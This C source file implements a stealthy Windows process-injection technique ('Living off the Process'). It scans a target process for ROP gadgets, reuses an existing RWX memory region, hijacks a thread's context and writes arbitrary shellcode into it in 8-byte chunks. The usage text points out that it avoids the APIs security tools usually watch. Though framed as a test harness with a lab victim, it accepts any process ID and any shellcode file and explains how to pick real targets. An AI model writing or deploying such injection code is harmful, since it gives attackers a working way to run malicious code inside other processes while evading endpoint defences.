/*
 * Technique 7: LOTP - Living off the Process
 *
 *   OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |
 *               PROCESS_QUERY_INFORMATION | SYNCHRONIZE)
 *   Toolhelp module snapshot + VirtualQueryEx/ReadProcessMemory gadget scan:
 *     - mov [rax], r8; ret   (4C 89 00 C3)
 *     - pop rsp; ret         (5C C3)
 *   VirtualQueryEx -> find an existing committed PAGE_EXECUTE_READWRITE region
 *   WriteProcessMemory -> only ROP chain / tiny stubs / restore stub / saved
 *                         CONTEXT / marker into that existing RWX region
 *   SuspendThread -> GetThreadContext -> SetThreadContext (RIP=first stub,
 *                     RSP=ROP chain) -> ResumeThread
 *   The stubs set R8 to 8-byte shellcode chunks and RAX to the shellcode target;
 *   the remote `mov [rax], r8; ret` gadget writes the payload in 8-byte chunks.
 *   The ROP chain ends with `pop rsp; ret` to a fake stack in the RWX region,
 *   which returns into the completed shellcode and then into a restore stub
 *   that writes a completion marker and calls ntdll!NtContinue with the saved
 *   original CONTEXT. The original RWX bytes are backed up and restored after
 *   the hijacked thread has returned to its original context.
 *
 * No VirtualAllocEx, no new RWX allocation, no CreateRemoteThread, and no APC.
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for payload completion / verification (default 5000)
 *   --thread-id <tid>     hijack the specified target thread
 *   --victim-mode <mode>  victim mode for --victim or spawned victim: rwx|sleep
 *   --rwx-base <addr>     force an existing RWX region containing this address
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: run victim for --victim-wait and exit
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define RESTORE_SETTLE_MS       250
#define VICTIM_RWX_SIZE         0x10000
#define FAKE_STACK_SIZE         0x4000
#define STUB_SIZE               32
#define COMPLETION_MARKER       0x50544F4CUL /* "LOTP" little-endian */
#define SCAN_CHUNK_SIZE         (1u << 20)

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

#ifndef THREAD_ENTRY_SUSPENDED
#define THREAD_ENTRY_SUSPENDED 0x00000001
#endif

#ifndef THREAD_QUERY_LIMITED_INFORMATION
#define THREAD_QUERY_LIMITED_INFORMATION 0x0800
#endif

#define THREAD_IS_TERMINATED_CLASS 20
#define THREAD_SUSPEND_COUNT_CLASS 35

typedef NTSTATUS (NTAPI *pNtQueryInformationThread)(
    HANDLE ThreadHandle,
    ULONG ThreadInformationClass,
    PVOID ThreadInformation,
    ULONG ThreadInformationLength,
    PULONG ReturnLength);

typedef HRESULT (WINAPI *pSetThreadDescription)(HANDLE hThread, PCWSTR lpThreadDescription);
typedef HRESULT (WINAPI *pGetThreadDescription)(HANDLE hThread, PWSTR *ppszThreadDescription);

typedef enum {
    VICTIM_MODE_RWX = 0,
    VICTIM_MODE_SLEEP = 1
} VictimMode;

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

typedef struct {
    WCHAR    name[64];
    ULONGLONG base;
    DWORD    size;
} ModuleInfo;

typedef struct {
    ModuleInfo *items;
    int         count;
    int         cap;
} ModuleList;

typedef struct {
    ULONGLONG addr;
    ULONGLONG offset;
    WCHAR     module[64];
    int       found;
} Gadget;

typedef struct {
    ULONGLONG base;
    ULONGLONG size;
    WCHAR     module[64];
} RwxRegion;

typedef struct {
    RwxRegion *items;
    int        count;
    int        cap;
} RwxList;

typedef struct {
    HANDLE handle;
    DWORD  tid;
    WCHAR  desc[64];
} ThreadInfo;

typedef struct {
    ThreadInfo *items;
    int         count;
    int         cap;
} ThreadSet;

typedef struct {
    ULONGLONG region_base;
    ULONGLONG region_size;
    ULONGLONG shell_addr;
    size_t    num_chunks;
    ULONGLONG rop_addr;
    size_t    rop_count;
    size_t    rop_size;
    ULONGLONG stubs_addr;
    size_t    stubs_size;
    ULONGLONG restore_addr;
    size_t    restore_size;
    ULONGLONG ctx_addr;
    size_t    ctx_size;
    ULONGLONG marker_addr;
    ULONGLONG stack_base;
    size_t    stack_size;
    ULONGLONG stack_ptr;
    size_t    used_span;
    SIZE_T    required_span;
} LotpLayout;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

static const char *g_prog = "app.exe";
static pNtQueryInformationThread g_pNtQueryInformationThread = NULL;
static pSetThreadDescription g_pSetThreadDescription = NULL;
static pGetThreadDescription g_pGetThreadDescription = NULL;

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--thread-id TID] [--victim-mode rwx|sleep] [--rwx-base ADDR]\n"
        "       %*s [--keep-victim]\n"
        "\n"
        "mechanism:\n"
        "  Living off the Process (LOTP): enumerate the target's loaded modules and\n"
        "  scan executable pages for `mov [rax], r8; ret` (4C 89 00 C3) and\n"
        "  `pop rsp; ret` (5C C3). Find an existing committed PAGE_EXECUTE_READWRITE\n"
        "  region (no VirtualAllocEx/new RWX allocation). WriteProcessMemory is used\n"
        "  only for the ROP chain, tiny per-chunk stubs, restore stub, saved CONTEXT,\n"
        "  marker and fake-stack pointers. The shellcode itself is written in 8-byte\n"
        "  chunks at the chosen RWX shellcode address by the remote `mov [rax], r8;\n"
        "  ret` gadget while the hijacked thread runs the stubs/ROP chain. A final\n"
        "  `pop rsp; ret` pivots to a clean fake stack in the RWX region, returns\n"
        "  into the completed shellcode, and shellcode `ret` lands on a restore stub\n"
        "  that writes a completion marker and calls ntdll!NtContinue with the saved\n"
        "  original CONTEXT. No CreateRemoteThread, APC, or fresh RWX allocation.\n"
        "preconditions:\n"
        "  same-user running x64 process with access rights PROCESS_VM_OPERATION |\n"
        "  PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | SYNCHRONIZE\n"
        "  and thread rights THREAD_GET_CONTEXT | THREAD_SET_CONTEXT |\n"
        "  THREAD_SUSPEND_RESUME. The target must already contain: (1) loaded modules\n"
        "  with both exact gadgets in executable memory (offsets are build/module\n"
        "  dependent and are discovered by scanning the live target; missing gadgets\n"
        "  cause a clean failure), (2) an existing committed PAGE_EXECUTE_READWRITE\n"
        "  region with room for the layout incl. a 0x4000 fake stack (the region must\n"
        "  be scratch/disposable because it is temporarily overwritten; original\n"
        "  bytes are backed up and restored), and (3) an existing suspendable,\n"
        "  non-terminated thread.\n"
        "lab victim (test harness only, not a generic real target):\n"
        "  --victim-mode rwx (default) allocates a 64 KiB PAGE_EXECUTE_READWRITE\n"
        "  region and creates an idle worker thread named procinj-lotp-worker that\n"
        "  loops in Sleep(50); --victim-mode sleep allocates the RWX region and the\n"
        "  injector uses the sleeping main thread. The RWX region and worker thread\n"
        "  exist only to provide deterministic lab preconditions.\n"
        "real target selection:\n"
        "  --pid PID [--thread-id TID] [--rwx-base ADDR]. The injector enumerates\n"
        "  modules and RWX regions, reports gadget module+offset and candidate RWX\n"
        "  regions, picks the largest RWX region that fits (or the region containing\n"
        "  --rwx-base), and fails gracefully if no gadget or suitable RWX region is\n"
        "  found. Use --thread-id for a known idle/waiting thread; without it the\n"
        "  first usable non-terminated/non-suspended thread is chosen (safety cannot\n"
        "  be proven remotely). Use create_temp_file to verify an existing --pid.\n"
        "cleanup:\n"
        "  the original RWX bytes are backed up before staging and restored after the\n"
        "  completion marker + settle window; the restore stub's NtContinue resumes\n"
        "  the hijacked thread with its original CONTEXT. On timeout after resume the\n"
        "  injector cannot safely restore the RWX bytes while the thread may still be\n"
        "  executing them, so it reports that the region was left modified. Spawned\n"
        "  victims are terminated unless --keep-victim is given.\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

static ULONGLONG align_up_u64(ULONGLONG v, ULONGLONG a)
{
    return (v + a - 1) & ~(a - 1);
}

static void wide_to_narrow(const WCHAR *w, char *out, size_t out_size)
{
    if (!w || !out || out_size == 0) {
        return;
    }
    if (WideCharToMultiByte(CP_ACP, 0, w, -1, out, (int)out_size, NULL, NULL) == 0) {
        out[0] = '\0';
    }
    out[out_size - 1] = '\0';
}

static void load_dynamic_apis(void)
{
    HMODULE h_ntdll = GetModuleHandleW(L"ntdll.dll");
    HMODULE h_k32   = GetModuleHandleW(L"kernel32.dll");

    if (h_ntdll) {
        g_pNtQueryInformationThread =
            (pNtQueryInformationThread)(void *)GetProcAddress(h_ntdll, "NtQueryInformationThread");
    }
    if (h_k32) {
        g_pSetThreadDescription =
            (pSetThreadDescription)(void *)GetProcAddress(h_k32, "SetThreadDescription");
        g_pGetThreadDescription =
            (pGetThreadDescription)(void *)GetProcAddress(h_k32, "GetThreadDescription");
    }
}

/* Duplicate a standard handle so it can be inherited by the victim process.
 * This lets injected shellcode that writes to STD_OUTPUT_HANDLE appear in our
 * own captured stdout. */
static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static const WCHAR *victim_mode_name(VictimMode mode)
{
    return mode == VICTIM_MODE_SLEEP ? L"sleep" : L"rwx";
}

static BOOL spawn_victim(DWORD wait_ms, VictimMode victim_mode, PROCESS_INFORMATION *pi)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[MAX_PATH + 192];
    STARTUPINFOW si;
    HANDLE h_in  = NULL;
    HANDLE h_out = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
             L"\"%ls\" --victim --victim-wait %lu --victim-mode %ls",
             exe, (unsigned long)wait_ms, victim_mode_name(victim_mode));

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_out = duplicate_inheritable(GetStdHandle(STD_OUTPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)  CloseHandle(h_in);
    if (h_out) CloseHandle(h_out);
    if (h_err) CloseHandle(h_err);

    return ok;
}

static DWORD WINAPI victim_worker_proc(LPVOID param)
{
    (void)param;
    /* Idle loop: always suspendable, never exits on its own, and resumes
     * normally after the hijacked context is restored. */
    for (;;) {
        Sleep(50);
    }
    return 0;
}

static int run_victim(DWORD wait_ms, VictimMode mode)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)wait_ms;
    HANDLE h_worker = NULL;
    LPVOID rwx = NULL;
    DWORD worker_tid = 0;

    /* Lab precondition: an existing scratch RWX/JIT-style region. It is
     * zero-filled and never used by the victim's own code. */
    rwx = VirtualAlloc(NULL, VICTIM_RWX_SIZE,
                       MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!rwx) {
        fprintf(stderr, "[-] victim RWX VirtualAlloc failed (error %lu)\n", GetLastError());
        return 1;
    }
    printf("[*] victim rwx region: 0x%p (%lu bytes, PAGE_EXECUTE_READWRITE)\n",
           rwx, (unsigned long)VICTIM_RWX_SIZE);

    if (mode == VICTIM_MODE_RWX) {
        h_worker = CreateThread(NULL, 0, victim_worker_proc, NULL, 0, &worker_tid);
        if (!h_worker) {
            fprintf(stderr, "[-] victim CreateThread failed (error %lu)\n", GetLastError());
            VirtualFree(rwx, 0, MEM_RELEASE);
            return 1;
        }
        if (g_pSetThreadDescription) {
            g_pSetThreadDescription(h_worker, L"procinj-lotp-worker");
        }
        printf("[*] victim worker thread: tid=%lu name=procinj-lotp-worker\n",
               (unsigned long)worker_tid);
    }

    /* Keep the main thread alive in slices so the process lifetime matches
     * --victim-wait without preventing process exit. */
    for (;;) {
        ULONGLONG now = GetTickCount64();
        ULONGLONG left;
        DWORD slice;
        if (now >= deadline) {
            break;
        }
        left = deadline - now;
        slice = left > 50 ? 50 : (DWORD)left;
        Sleep(slice);
    }

    if (h_worker) {
        CloseHandle(h_worker);
    }
    VirtualFree(rwx, 0, MEM_RELEASE);
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static void free_module_list(ModuleList *ml)
{
    free(ml->items);
    ZeroMemory(ml, sizeof(*ml));
}

static BOOL load_target_modules(DWORD pid, ModuleList *ml)
{
    HANDLE snap;
    MODULEENTRY32W me;
    BOOL more;

    ZeroMemory(ml, sizeof(*ml));
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] module snapshot for pid %lu failed (error %lu)\n",
                (unsigned long)pid, GetLastError());
        return FALSE;
    }

    ZeroMemory(&me, sizeof(me));
    me.dwSize = sizeof(me);
    more = Module32FirstW(snap, &me);
    while (more) {
        if (ml->count == ml->cap) {
            int new_cap = ml->cap == 0 ? 64 : ml->cap * 2;
            ModuleInfo *new_items = (ModuleInfo *)realloc(
                ml->items, (size_t)new_cap * sizeof(ModuleInfo));
            if (!new_items) {
                CloseHandle(snap);
                free_module_list(ml);
                return FALSE;
            }
            ml->items = new_items;
            ml->cap = new_cap;
        }
        ZeroMemory(&ml->items[ml->count], sizeof(ModuleInfo));
        wcsncpy(ml->items[ml->count].name, me.szModule,
                sizeof(ml->items[ml->count].name) / sizeof(WCHAR) - 1);
        ml->items[ml->count].base = (ULONGLONG)(ULONG_PTR)me.modBaseAddr;
        ml->items[ml->count].size = me.modBaseSize;
        ml->count++;
        more = Module32NextW(snap, &me);
    }
    CloseHandle(snap);
    return ml->count > 0;
}

static BOOL find_module_for_address(const ModuleList *ml, ULONGLONG addr,
                                    const ModuleInfo **out_mod, ULONGLONG *offset_out)
{
    int i;
    for (i = 0; i < ml->count; i++) {
        ULONGLONG base = ml->items[i].base;
        ULONGLONG end = base + (ULONGLONG)ml->items[i].size;
        if (addr >= base && addr < end) {
            if (out_mod) {
                *out_mod = &ml->items[i];
            }
            if (offset_out) {
                *offset_out = addr - base;
            }
            return TRUE;
        }
    }
    return FALSE;
}

static BOOL resolve_remote_ntdll_export(const ModuleList *modules,
                                        const char *export_name,
                                        ULONGLONG *remote_addr_out)
{
    HMODULE local_base;
    FARPROC local_proc;
    ULONGLONG offset = 0;
    ULONGLONG remote_base = 0;
    int i;

    local_base = GetModuleHandleW(L"ntdll.dll");
    if (!local_base) {
        fprintf(stderr, "[-] local ntdll.dll not found\n");
        return FALSE;
    }
    local_proc = GetProcAddress(local_base, export_name);
    if (!local_proc) {
        fprintf(stderr, "[-] local ntdll!%s not found\n", export_name);
        return FALSE;
    }
    offset = (ULONGLONG)((ULONG_PTR)local_proc - (ULONG_PTR)local_base);

    for (i = 0; i < modules->count; i++) {
        if (_wcsicmp(modules->items[i].name, L"ntdll.dll") == 0) {
            remote_base = modules->items[i].base;
            break;
        }
    }
    if (remote_base == 0) {
        fprintf(stderr, "[-] ntdll.dll not found in target module list\n");
        return FALSE;
    }

    *remote_addr_out = remote_base + offset;
    printf("[+] remote ntdll!%s: target ntdll=0x%p local=0x%p offset=0x%llx -> 0x%p\n",
           export_name, (void *)(ULONG_PTR)remote_base, (void *)local_base,
           (unsigned long long)offset, (void *)(ULONG_PTR)*remote_addr_out);
    return TRUE;
}

static BOOL is_executable_protect(DWORD protect)
{
    DWORD p;
    if (protect & (PAGE_GUARD | PAGE_NOACCESS)) {
        return FALSE;
    }
    p = protect & 0xFF;
    return p == PAGE_EXECUTE ||
           p == PAGE_EXECUTE_READ ||
           p == PAGE_EXECUTE_READWRITE ||
           p == PAGE_EXECUTE_WRITECOPY;
}

static void record_gadget(Gadget *g, const ModuleInfo *mod, ULONGLONG addr)
{
    g->addr = addr;
    g->offset = addr - mod->base;
    wcsncpy(g->module, mod->name, sizeof(g->module) / sizeof(WCHAR) - 1);
    g->module[sizeof(g->module) / sizeof(WCHAR) - 1] = L'\0';
    g->found = 1;
    printf("[+] gadget found: 0x%p (in %ls+0x%llx)\n",
           (void *)(ULONG_PTR)addr, g->module, (unsigned long long)g->offset);
}

/* Scan executable pages of loaded modules for the exact LOTP gadgets. Gadget
 * offsets are module/build dependent, so nothing is hardcoded. */
static BOOL scan_gadgets(HANDLE h_proc, const ModuleList *modules,
                         Gadget *write_g, Gadget *pivot_g)
{
    static const BYTE pat_write[] = { 0x4C, 0x89, 0x00, 0xC3 }; /* mov [rax], r8; ret */
    static const BYTE pat_pivot[] = { 0x5C, 0xC3 };             /* pop rsp; ret */
    BYTE *buf;
    int mi;

    ZeroMemory(write_g, sizeof(*write_g));
    ZeroMemory(pivot_g, sizeof(*pivot_g));

    buf = (BYTE *)malloc(SCAN_CHUNK_SIZE);
    if (!buf) {
        fprintf(stderr, "[-] out of memory allocating gadget scan buffer\n");
        return FALSE;
    }

    printf("[*] scanning %d target module(s) for gadgets: "
           "mov [rax], r8; ret (4C 89 00 C3) and pop rsp; ret (5C C3)\n",
           modules->count);

    for (mi = 0; mi < modules->count && !(write_g->found && pivot_g->found); mi++) {
        const ModuleInfo *mod = &modules->items[mi];
        ULONGLONG mod_start = mod->base;
        ULONGLONG mod_end = mod->base + (ULONGLONG)mod->size;
        ULONGLONG cur = mod_start;

        while (cur < mod_end && !(write_g->found && pivot_g->found)) {
            MEMORY_BASIC_INFORMATION mbi;
            ULONGLONG reg_start, reg_end;
            SIZE_T q = VirtualQueryEx(h_proc, (LPCVOID)(ULONG_PTR)cur,
                                      &mbi, sizeof(mbi));
            if (q != sizeof(mbi)) {
                break;
            }
            reg_start = (ULONGLONG)(ULONG_PTR)mbi.BaseAddress;
            reg_end = reg_start + (ULONGLONG)mbi.RegionSize;
            if (reg_end <= cur) {
                break;
            }

            if (mbi.State == MEM_COMMIT && is_executable_protect(mbi.Protect)) {
                ULONGLONG scan_start = cur > reg_start ? cur : reg_start;
                ULONGLONG scan_end = reg_end < mod_end ? reg_end : mod_end;
                ULONGLONG pos = scan_start;

                while (pos < scan_end && !(write_g->found && pivot_g->found)) {
                    ULONGLONG remaining = scan_end - pos;
                    SIZE_T to_read = remaining > SCAN_CHUNK_SIZE ?
                        SCAN_CHUNK_SIZE : (SIZE_T)remaining;
                    SIZE_T rd = 0;
                    SIZE_T j;

                    if (ReadProcessMemory(h_proc, (LPCVOID)(ULONG_PTR)pos,
                                          buf, to_read, &rd) && rd > 0) {
                        for (j = 0; j + sizeof(pat_write) <= rd; j++) {
                            if (!write_g->found &&
                                memcmp(buf + j, pat_write, sizeof(pat_write)) == 0) {
                                record_gadget(write_g, mod, pos + (ULONGLONG)j);
                            }
                            if (!pivot_g->found &&
                                j + sizeof(pat_pivot) <= rd &&
                                memcmp(buf + j, pat_pivot, sizeof(pat_pivot)) == 0) {
                                record_gadget(pivot_g, mod, pos + (ULONGLONG)j);
                            }
                            if (write_g->found && pivot_g->found) {
                                break;
                            }
                        }
                    }
                    if (remaining <= SCAN_CHUNK_SIZE) {
                        break;
                    }
                    /* overlap by 8 bytes so a pattern cannot be missed at a chunk edge */
                    pos += SCAN_CHUNK_SIZE - 8;
                }
            }

            if (reg_end >= mod_end || reg_end <= cur) {
                break;
            }
            cur = reg_end;
        }
    }

    free(buf);

    if (!write_g->found) {
        fprintf(stderr, "[-] gadget `mov [rax], r8; ret` (4C 89 00 C3) not found in "
                        "executable pages of loaded target modules\n");
    }
    if (!pivot_g->found) {
        fprintf(stderr, "[-] gadget `pop rsp; ret` (5C C3) not found in executable "
                        "pages of loaded target modules\n");
    }
    return write_g->found && pivot_g->found;
}

static void free_rwx_list(RwxList *rl)
{
    free(rl->items);
    ZeroMemory(rl, sizeof(*rl));
}

static BOOL collect_rwx_regions(HANDLE h_proc, const ModuleList *modules, RwxList *rl)
{
    ULONGLONG address = 0;
    const ULONGLONG max_user = 0x00007FFFFFFF0000ULL;
    MEMORY_BASIC_INFORMATION mbi;

    ZeroMemory(rl, sizeof(*rl));
    while (address < max_user) {
        SIZE_T q;
        ULONGLONG base, size, next;
        DWORD p;

        q = VirtualQueryEx(h_proc, (LPCVOID)(ULONG_PTR)address, &mbi, sizeof(mbi));
        if (q != sizeof(mbi)) {
            break;
        }
        base = (ULONGLONG)(ULONG_PTR)mbi.BaseAddress;
        size = (ULONGLONG)mbi.RegionSize;
        if (size == 0) {
            break;
        }

        p = mbi.Protect & 0xFF;
        if (mbi.State == MEM_COMMIT &&
            p == PAGE_EXECUTE_READWRITE &&
            !(mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS)) &&
            size >= 0x1000) {
            if (rl->count == rl->cap) {
                int new_cap = rl->cap == 0 ? 16 : rl->cap * 2;
                RwxRegion *new_items = (RwxRegion *)realloc(
                    rl->items, (size_t)new_cap * sizeof(RwxRegion));
                if (!new_items) {
                    free_rwx_list(rl);
                    return FALSE;
                }
                rl->items = new_items;
                rl->cap = new_cap;
            }
            ZeroMemory(&rl->items[rl->count], sizeof(RwxRegion));
            rl->items[rl->count].base = base;
            rl->items[rl->count].size = size;
            {
                const ModuleInfo *mod = NULL;
                if (find_module_for_address(modules, base, &mod, NULL) && mod) {
                    wcsncpy(rl->items[rl->count].module, mod->name,
                            sizeof(rl->items[rl->count].module) / sizeof(WCHAR) - 1);
                } else {
                    wcsncpy(rl->items[rl->count].module, L"<private>",
                            sizeof(rl->items[rl->count].module) / sizeof(WCHAR) - 1);
                }
            }
            rl->count++;
        }

        next = base + size;
        if (next <= address) {
            if (address > max_user - 0x1000) {
                break;
            }
            address += 0x1000;
        } else {
            address = next;
        }
    }
    return TRUE;
}

/* Calculate the minimum RWX region size needed for the whole layout:
 * shellcode area + ROP chain + stubs + restore stub + saved CONTEXT + marker
 * + page-aligned fake stack (0x4000). */
static SIZE_T lotp_required_span(DWORD sc_size)
{
    ULONGLONG cursor = 0;
    size_t num_chunks = ((size_t)sc_size + 7u) / 8u;
    size_t rop_count = num_chunks * 2u + 1u;

    cursor += align_up_u64((ULONGLONG)sc_size, 16);
    cursor += align_up_u64((ULONGLONG)rop_count * 8ULL, 16);
    cursor += (ULONGLONG)num_chunks * STUB_SIZE;
    cursor += align_up_u64(64, 16);
    cursor += align_up_u64((ULONGLONG)sizeof(CONTEXT), 16);
    cursor += 16;
    cursor = align_up_u64(cursor, 0x1000);
    cursor += FAKE_STACK_SIZE;
    return (SIZE_T)cursor;
}

static BOOL compute_layout(ULONGLONG base, SIZE_T region_size, DWORD sc_size,
                           LotpLayout *L)
{
    ULONGLONG cursor = 0;
    ULONGLONG need;

    ZeroMemory(L, sizeof(*L));
    L->region_base = base;
    L->region_size = (ULONGLONG)region_size;
    L->num_chunks = ((size_t)sc_size + 7u) / 8u;
    L->rop_count = L->num_chunks * 2u + 1u;

    L->shell_addr = base + cursor;
    cursor += align_up_u64((ULONGLONG)sc_size, 16);

    L->rop_addr = base + cursor;
    L->rop_size = (size_t)align_up_u64((ULONGLONG)L->rop_count * 8ULL, 16);
    cursor += (ULONGLONG)L->rop_size;

    L->stubs_addr = base + cursor;
    L->stubs_size = L->num_chunks * STUB_SIZE;
    cursor += (ULONGLONG)L->stubs_size;

    L->restore_addr = base + cursor;
    L->restore_size = (size_t)align_up_u64(64, 16);
    cursor += (ULONGLONG)L->restore_size;

    L->ctx_addr = base + cursor;
    L->ctx_size = (size_t)align_up_u64((ULONGLONG)sizeof(CONTEXT), 16);
    cursor += (ULONGLONG)L->ctx_size;

    L->marker_addr = base + cursor;
    cursor += 16;

    L->stack_base = base + align_up_u64(cursor, 0x1000);
    L->stack_size = FAKE_STACK_SIZE;
    L->stack_ptr = L->stack_base + L->stack_size - 0x10;
    L->used_span = (size_t)(L->stack_ptr + 0x10 - base);
    L->required_span = lotp_required_span(sc_size);
    need = (ULONGLONG)cursor;
    need = align_up_u64(need, 0x1000) + FAKE_STACK_SIZE;

    if (region_size == 0 || (ULONGLONG)region_size < need) {
        return FALSE;
    }
    return TRUE;
}

static BOOL select_rwx_region(const RwxList *rl, DWORD sc_size,
                              ULONGLONG forced_base, LotpLayout *layout,
                              const RwxRegion **region_out,
                              char *error, size_t error_size)
{
    const RwxRegion *best = NULL;
    SIZE_T required = lotp_required_span(sc_size);
    int i;

    for (i = 0; i < rl->count; i++) {
        const RwxRegion *r = &rl->items[i];
        if (forced_base != 0) {
            if (forced_base >= r->base && forced_base < r->base + r->size) {
                best = r;
                break;
            }
        } else if (r->size >= (ULONGLONG)required) {
            if (!best || r->size > best->size) {
                best = r;
            }
        }
    }

    if (!best) {
        if (forced_base != 0) {
            snprintf(error, error_size,
                     "no existing committed RWX region contains --rwx-base 0x%llx",
                     (unsigned long long)forced_base);
        } else if (rl->count == 0) {
            snprintf(error, error_size,
                     "no existing committed PAGE_EXECUTE_READWRITE region found "
                     "(need at least %lu bytes including 0x%x fake stack)",
                     (unsigned long)required, FAKE_STACK_SIZE);
        } else {
            ULONGLONG max_size = 0;
            int j;
            for (j = 0; j < rl->count; j++) {
                if (rl->items[j].size > max_size) {
                    max_size = rl->items[j].size;
                }
            }
            snprintf(error, error_size,
                     "no existing RWX region is large enough for layout: need %lu bytes "
                     "including 0x%x fake stack (found %d candidate(s); largest=%lu bytes)",
                     (unsigned long)required, FAKE_STACK_SIZE, rl->count,
                     (unsigned long)max_size);
        }
        return FALSE;
    }

    if (!compute_layout(best->base, (SIZE_T)best->size, sc_size, layout)) {
        snprintf(error, error_size,
                 "RWX region 0x%llx size 0x%llx cannot fit layout (%lu bytes required)",
                 (unsigned long long)best->base, (unsigned long long)best->size,
                 (unsigned long)required);
        return FALSE;
    }
    if (forced_base != 0) {
        printf("[+] forced RWX region selected via --rwx-base 0x%llx: base=0x%p size=0x%llx\n",
               (unsigned long long)forced_base,
               (void *)(ULONG_PTR)best->base, (unsigned long long)best->size);
    }
    *region_out = best;
    return TRUE;
}

static void free_thread_set(ThreadSet *ts)
{
    int i;
    for (i = 0; i < ts->count; i++) {
        if (ts->items[i].handle) {
            CloseHandle(ts->items[i].handle);
        }
    }
    free(ts->items);
    ZeroMemory(ts, sizeof(*ts));
}

static BOOL query_thread_ulong(HANDLE h_thread, ULONG info_class, ULONG *value_out)
{
    ULONG value = 0;
    NTSTATUS status;

    if (!g_pNtQueryInformationThread) {
        return FALSE;
    }
    status = g_pNtQueryInformationThread(h_thread, info_class,
                                         &value, sizeof(value), NULL);
    if (!NT_SUCCESS(status)) {
        return FALSE;
    }
    *value_out = value;
    return TRUE;
}

static BOOL add_thread(ThreadSet *ts, DWORD tid, int report_errors)
{
    HANDLE h;
    ThreadInfo *new_items;
    ULONG terminated = 0;
    ULONG suspend_count = 0;
    WCHAR desc[64];

    h = OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME |
                   THREAD_QUERY_INFORMATION | THREAD_QUERY_LIMITED_INFORMATION,
                   FALSE, tid);
    if (!h) {
        h = OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME,
                       FALSE, tid);
    }
    if (!h) {
        if (report_errors) {
            fprintf(stderr, "[-] OpenThread(%lu) failed (error %lu; needs "
                            "THREAD_GET_CONTEXT|THREAD_SET_CONTEXT|THREAD_SUSPEND_RESUME)\n",
                    (unsigned long)tid, GetLastError());
        }
        return FALSE;
    }

    if (query_thread_ulong(h, THREAD_IS_TERMINATED_CLASS, &terminated) &&
        terminated != 0) {
        if (report_errors) {
            fprintf(stderr, "[-] thread %lu is terminated\n", (unsigned long)tid);
        }
        CloseHandle(h);
        return FALSE;
